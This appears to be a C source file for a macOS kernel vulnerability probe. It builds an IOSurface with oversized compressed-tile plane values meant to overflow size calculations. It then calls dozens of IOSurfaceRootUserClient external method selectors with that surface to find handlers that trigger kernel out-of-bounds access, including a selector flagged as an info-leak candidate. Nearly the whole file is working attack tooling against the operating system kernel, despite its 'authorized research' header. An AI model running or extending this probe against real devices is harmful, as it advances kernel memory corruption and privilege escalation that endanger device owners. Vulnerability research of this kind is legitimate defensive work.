/*
 * IOSurface External Method Handler Probe
 * =========================================
 *
 * Systematically calls each of the 64 IOSurfaceRootUserClient external method
 * selectors with an overflow surface to find which handlers consume the
 * compressed tile metadata and might trigger kernel-side OOB access.
 *
 * Key selectors of interest:
 *   0  = s_create_surface (creates surfaces — we use this for setup)
 *   6  = s_copy_surface (surface-to-surface copy — may use tile metadata)
 *   9  = s_set_value (serialized property set)
 *   10 = s_get_value (serialized property get)
 *   31 = s_set_cmp_tile_data_used_of_plane (compressed tile operation!)
 *   32 = s_get_graphics_comm_page_address (info leak candidate)
 *   53 = s_set_data_property (raw data)
 *   54 = s_get_data_property (raw data retrieval)
 *   57 = s_set_corevideo_bridged_keys (another serialized path)
 *
 * Build:
 *   clang -O2 -framework IOSurface -framework CoreFoundation -framework IOKit \
 *         -o iosurface_handler_probe iosurface_handler_probe.c
 *
 * Authorized security research on owned devices.
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>

#ifdef __APPLE__
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>
#endif

static FILE *g_log = NULL;

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

#ifdef __APPLE__

static void set_int(CFMutableDictionaryRef d, const char *key, int val) {
    CFDictionarySetValue(d, CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8),
        CFNumberCreate(NULL, kCFNumberIntType, &val));
}

static void set_i64(CFMutableDictionaryRef d, const char *key, long long val) {
    CFDictionarySetValue(d, CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8),
        CFNumberCreate(NULL, kCFNumberLongLongType, &val));
}

static IOSurfaceRef create_overflow_surface(void) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    set_int(props, "IOSurfaceWidth", 64);
    set_int(props, "IOSurfaceHeight", 64);
    set_int(props, "IOSurfaceBytesPerElement", 4);
    set_int(props, "IOSurfacePixelFormat", 0x42475241);
    set_int(props, "IOSurfaceSliceCount", 2);

    CFMutableDictionaryRef pi = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    set_int(pi, "IOSurfacePlaneWidth", 64);
    set_int(pi, "IOSurfacePlaneHeight", 64);
    set_int(pi, "IOSurfacePlaneBytesPerElement", 4);
    set_int(pi, "IOSurfacePlaneWidthInCompressedTiles", 65536);
    set_int(pi, "IOSurfacePlaneHeightInCompressedTiles", 65537);
    set_int(pi, "IOSurfacePlaneBytesPerTileData", 1);
    set_i64(pi, "IOSurfacePlaneDataRegionBytesPerSlice", 65536LL);

    CFArrayRef planes = CFArrayCreate(NULL, (const void **)&pi, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(props, CFSTR("IOSurfacePlaneInfo"), planes);

    IOSurfaceRef surf = IOSurfaceCreate(props);
    CFRelease(planes);
    CFRelease(pi);
    CFRelease(props);
    return surf;
}

static IOSurfaceRef create_normal_surface(void) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    set_int(props, "IOSurfaceWidth", 64);
    set_int(props, "IOSurfaceHeight", 64);
    set_int(props, "IOSurfaceBytesPerElement", 4);
    set_int(props, "IOSurfacePixelFormat", 0x42475241);
    IOSurfaceRef surf = IOSurfaceCreate(props);
    CFRelease(props);
    return surf;
}

static const char *selector_names[] = {
    [0]  = "s_create_surface",
    [1]  = "s_release_surface",
    [2]  = "s_lock_surface",
    [3]  = "s_unlock_surface",
    [4]  = "s_get_surface_use_count",
    [5]  = "s_increment_surface_use_count",
    [6]  = "s_copy_surface",
    [7]  = "s_get_surface_address",
    [8]  = "s_set_surface_notify",
    [9]  = "s_set_value",
    [10] = "s_get_value",
    [11] = "s_remove_value",
    [12] = "s_remove_all_values",
    [13] = "s_copy_values",
    [14] = "s_get_surface_history_id",
    [15] = "s_set_surface_history_id",
    [16] = "s_lookup_surface",
    [17] = "s_get_surface_client_id",
    [18] = "s_set_surface_caching_mode",
    [19] = "s_get_surface_caching_mode",
    [20] = "s_set_protection_options",
    [21] = "s_get_protection_options",
    [22] = "s_set_purgeable",
    [23] = "s_get_purgeable_state",
    [24] = "s_set_dirty_region",
    [25] = "s_set_name",
    [26] = "s_get_name",
    [27] = "s_set_timestamp",
    [28] = "s_get_timestamp",
    [29] = "s_set_plane_cmp_type",
    [30] = "s_get_plane_cmp_type",
    [31] = "s_set_cmp_tile_data_used_of_plane",
    [32] = "s_get_graphics_comm_page_address",
    [53] = "s_set_data_property",
    [54] = "s_get_data_property",
    [57] = "s_set_corevideo_bridged_keys",
};

int main(int argc, char **argv) {
    g_log = fopen("/tmp/handler_probe.log", "w");

    logmsg("=== IOSurface External Method Handler Probe ===\n");
    logmsg("Date: %s\n", __DATE__);

    /* Create the overflow surface */
    IOSurfaceRef overflow = create_overflow_surface();
    if (!overflow) {
        logmsg("FATAL: cannot create overflow surface\n");
        return 1;
    }
    uint32_t overflow_id = IOSurfaceGetID(overflow);
    size_t alloc_sz = IOSurfaceGetAllocSize(overflow);
    logmsg("Overflow surface: id=%u alloc=%zu\n", overflow_id, alloc_sz);

    /* Create a normal surface for comparison */
    IOSurfaceRef normal = create_normal_surface();
    if (!normal) {
        logmsg("FATAL: cannot create normal surface\n");
        return 1;
    }
    uint32_t normal_id = IOSurfaceGetID(normal);
    logmsg("Normal surface: id=%u alloc=%zu\n", normal_id, IOSurfaceGetAllocSize(normal));

    /* Open raw IOKit connection */
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        logmsg("FATAL: cannot find IOSurfaceRoot\n");
        return 1;
    }
    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        logmsg("FATAL: cannot open IOSurface connection: 0x%x\n", kr);
        return 1;
    }
    logmsg("IOKit connection: 0x%x\n\n", conn);

    /* Probe interesting selectors with the overflow surface ID as scalar input */
    logmsg("--- Phase 1: Scalar-input selectors with overflow surface ID ---\n");
    int interesting_selectors[] = {
        2, 3, 4, 5, 6, 7, 10, 11, 12, 13, 14, 15, 16, 17,
        18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32
    };
    int n_sel = sizeof(interesting_selectors) / sizeof(interesting_selectors[0]);

    for (int i = 0; i < n_sel; i++) {
        uint32_t sel = interesting_selectors[i];
        const char *name = (sel < 58 && selector_names[sel]) ? selector_names[sel] : "unknown";

        /* Try with overflow surface ID as first scalar */
        uint64_t scalar_in[6] = { overflow_id, 0, 0, 0, 0, 0 };
        uint64_t scalar_out[16] = {0};
        uint32_t scalar_out_cnt = 16;
        uint8_t struct_out[2048] = {0};
        size_t struct_out_sz = sizeof(struct_out);

        kr = IOConnectCallMethod(
            conn, sel,
            scalar_in, 1,     /* 1 scalar in */
            NULL, 0,          /* no struct in */
            scalar_out, &scalar_out_cnt,
            struct_out, &struct_out_sz);

        logmsg("  sel %2u %-40s kr=0x%08x", sel, name, kr);
        if (kr == 0) {
            logmsg(" SUCCESS out[0]=0x%llx", scalar_out[0]);
            if (struct_out_sz > 0) logmsg(" struct=%zu", struct_out_sz);
        }
        logmsg("\n");
    }

    /* Phase 2: Try s_set_cmp_tile_data_used_of_plane with overflow surface */
    logmsg("\n--- Phase 2: s_set_cmp_tile_data_used_of_plane (sel 31) ---\n");
    for (int plane = 0; plane < 4; plane++) {
        for (int value = 0; value < 3; value++) {
            uint64_t sin[6] = { overflow_id, plane, value * 1024, 0, 0, 0 };
            uint64_t sout[16] = {0};
            uint32_t sout_cnt = 16;

            kr = IOConnectCallMethod(conn, 31, sin, 3, NULL, 0,
                                      sout, &sout_cnt, NULL, NULL);
            logmsg("  plane=%d value=%d kr=0x%08x", plane, value * 1024, kr);
            if (kr == 0) logmsg(" SUCCESS");
            logmsg("\n");
        }
    }

    /* Phase 3: Try s_copy_surface — this might trigger tile-aware copy */
    logmsg("\n--- Phase 3: s_copy_surface (sel 6) ---\n");
    {
        /* Copy overflow -> normal */
        uint64_t sin[6] = { overflow_id, normal_id, 0, 0, 0, 0 };
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;

        kr = IOConnectCallMethod(conn, 6, sin, 2, NULL, 0,
                                  sout, &sout_cnt, NULL, NULL);
        logmsg("  copy overflow->normal: kr=0x%08x\n", kr);

        /* Copy normal -> overflow */
        sin[0] = normal_id;
        sin[1] = overflow_id;
        kr = IOConnectCallMethod(conn, 6, sin, 2, NULL, 0,
                                  sout, &sout_cnt, NULL, NULL);
        logmsg("  copy normal->overflow: kr=0x%08x\n", kr);
    }

    /* Phase 4: Try s_set_purgeable on overflow surface */
    logmsg("\n--- Phase 4: s_set_purgeable (sel 22) ---\n");
    for (int mode = 0; mode < 4; mode++) {
        uint64_t sin[6] = { overflow_id, mode, 0, 0, 0, 0 };
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;

        kr = IOConnectCallMethod(conn, 22, sin, 2, NULL, 0,
                                  sout, &sout_cnt, NULL, NULL);
        logmsg("  mode=%d: kr=0x%08x", mode, kr);
        if (kr == 0) logmsg(" SUCCESS old_state=%llu", sout[0]);
        logmsg("\n");
    }

    /* Phase 5: Try s_set_plane_cmp_type (sel 29) */
    logmsg("\n--- Phase 5: s_set_plane_cmp_type (sel 29) ---\n");
    for (int plane = 0; plane < 2; plane++) {
        for (int ctype = 0; ctype < 8; ctype++) {
            uint64_t sin[6] = { overflow_id, plane, ctype, 0, 0, 0 };
            uint64_t sout[16] = {0};
            uint32_t sout_cnt = 16;

            kr = IOConnectCallMethod(conn, 29, sin, 3, NULL, 0,
                                      sout, &sout_cnt, NULL, NULL);
            logmsg("  plane=%d ctype=%d: kr=0x%08x", plane, ctype, kr);
            if (kr == 0) logmsg(" SUCCESS");
            logmsg("\n");
        }
    }

    /* Phase 6: IOConnectMapMemory with overflow surface */
    logmsg("\n--- Phase 6: IOConnectMapMemory ---\n");
    for (uint32_t memtype = 0; memtype < 5; memtype++) {
        mach_vm_address_t addr = 0;
        mach_vm_size_t size = 0;
        kr = IOConnectMapMemory64(conn, memtype, mach_task_self(),
                                   &addr, &size, kIOMapAnywhere);
        logmsg("  type=%u: kr=0x%08x", memtype, kr);
        if (kr == 0) {
            logmsg(" addr=0x%llx size=0x%llx", addr, size);
            IOConnectUnmapMemory64(conn, memtype, mach_task_self(), addr);
        }
        logmsg("\n");
    }

    /* Phase 7: s_get_graphics_comm_page_address (info leak) */
    logmsg("\n--- Phase 7: s_get_graphics_comm_page_address (sel 32) ---\n");
    {
        uint64_t sout[16] = {0};
        uint32_t sout_cnt = 16;
        uint8_t struct_out[64] = {0};
        size_t struct_out_sz = sizeof(struct_out);

        kr = IOConnectCallMethod(conn, 32, NULL, 0, NULL, 0,
                                  sout, &sout_cnt, struct_out, &struct_out_sz);
        logmsg("  kr=0x%08x scalar_out_cnt=%u struct_out_sz=%zu\n", kr, sout_cnt, struct_out_sz);
        if (kr == 0) {
            for (uint32_t j = 0; j < sout_cnt && j < 4; j++)
                logmsg("  scalar_out[%u] = 0x%016llx\n", j, sout[j]);
            if (struct_out_sz > 0) {
                logmsg("  struct_out:");
                for (size_t j = 0; j < struct_out_sz && j < 32; j++)
                    logmsg(" %02x", struct_out[j]);
                logmsg("\n");
            }
        }
    }

    logmsg("\n=== Probe complete ===\n");

    CFRelease(overflow);
    CFRelease(normal);
    IOServiceClose(conn);
    if (g_log) fclose(g_log);
    return 0;
}

#else
int main(void) {
    printf("This probe requires macOS with IOSurface framework.\n");
    return 1;
}
#endif
